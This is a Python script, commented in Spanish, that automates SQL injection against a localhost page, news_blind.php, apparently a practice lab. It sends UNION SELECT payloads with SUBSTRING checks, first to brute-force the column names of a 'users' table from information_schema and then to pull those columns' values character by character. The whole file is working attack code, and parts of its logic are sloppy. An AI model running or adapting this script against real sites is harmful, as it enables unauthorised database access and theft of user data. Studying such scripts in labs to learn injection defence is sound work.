# Lista para almacenar valores exitosos
import string

import requests
from bs4 import BeautifulSoup

exitosos_list = []
values = []

# Caracteres incluyendo letras, números y algunos especiales (excluyendo '+')
characters = string.ascii_letters + string.digits + "!@#$%^&*()_-=[]{}|;':,.<>?/`~"

# Construimos la URL con el valor actual de id y posición
url_template = "http://localhost/news_blind.php?id=88 UNION SELECT null, null, column_name FROM information_schema.columns WHERE table_name = 'users' AND SUBSTRING(column_name, 1, {position}) = '{char}'"

# Iteramos sobre las posiciones
for position in range(1, len(characters) + 1):
    position_values = []  # Lista para almacenar los valores exitosos en esta posición
    for char in characters:
        # Convertimos a minúsculas tanto el carácter actual como el resultado de la versión
        url = url_template.format(position=position, char=char.lower())
        try:
            # Realizamos la consulta a la URL
            response = requests.get(url)

            # Revisamos el código de respuesta
            if response.status_code == 200:
                # Analizamos el contenido HTML de la respuesta
                soup = BeautifulSoup(response.text, 'html.parser')

                # Buscamos la tabla en el HTML
                table = soup.find('table')

                # Verificamos si la tabla tiene al menos una fila
                if table and table.find('tr') and table.find('tr').find_next('tr'):
                    # Agregamos el carácter a la lista de valores exitosos
                    position_values.append(char)

                    # Recorremos las filas de la tabla para obtener el resto de los caracteres
                    for row in table.find_all('tr'):
                        for col in row.find_all('td'):
                            # Verificamos si el valor es distinto de null
                            if col.text != "null":
                                position_values.append(col.text)

            else:
                # Imprimimos un mensaje de error si la respuesta no es exitosa
                print(f"Posición {position}: ID {char} - Error: código de respuesta {response.status_code}")

        except Exception as e:
            # Manejamos cualquier excepción durante la ejecución
            print(f"Posición {position}: ID {char} - Error inesperado: {str(e)}")

    # Agregamos la lista de valores exitosos para esta posición a la lista principal
    exitosos_list.append(position_values)
exitosos_list_sin_duplicados = set([value for sublist in exitosos_list for value in sublist if len(value) > 1])


# Imprimimos los valores exitosos sin duplicados
print("Valores exitosos sin duplicados:", exitosos_list_sin_duplicados)
###################################################################################################





####################################################################################################
# Lista de coincidencias
matches = []
#url_template_values = "http://localhost/news_blind.php?id=88 UNION SELECT 'null', 'null', SUBSTRING({column},1, {position}) FROM users WHERE name = '{char}'"
#url_template_values="http://localhost/news_blind.php?id=88 UNION SELECT 'null', 'null', SUBSTRING({column}, 1, {position}) FROM users WHERE name = '{char}'"
#url_template_values = "http://localhost/news_blind.php?id=88 UNION SELECT 'null', 'null', {column} FROM users WHERE {column} LIKE '{char}'"
url_template_values = "http://localhost/news_blind.php?id=88 UNION SELECT null, {column}, null FROM users WHERE SUBSTRING({column}, {position}, 1) = {char}"

# Iteramos sobre las columnas
for column in exitosos_list_sin_duplicados:
    # Iteramos sobre las posiciones
    for position in range(1, len(characters) + 1):
        # Iteramos sobre los caracteres
        for char in characters:
            # Convertimos a minúsculas tanto el carácter actual como el resultado de la versión
            if char.isdigit():
                url2 = url_template_values.format(column=column,position=position, char=char)
            else:
                url2 = url_template_values.format(column=column,position=position, char=char.lower())

            try:
                # Realizamos la consulta a la URL
                response = requests.get(url2)

                # Revisamos el código de respuesta
                if response.status_code == 200:
                    # Analizamos el contenido HTML de la respuesta
                    soup = BeautifulSoup(response.text, 'html.parser')

                    # Buscamos la tabla en el HTML
                    table = soup.find('table')
                    #print(table)

                    # Verificamos si la tabla tiene al menos una fila
                    if table and table.find('tr') and table.find('tr').find_next('tr'):
                        matches.append(table.find_all('td')[position].text)

            except Exception as e:
                a = str(e)

# Imprimimos los valores exitosos
print("rows exitosas:", matches)
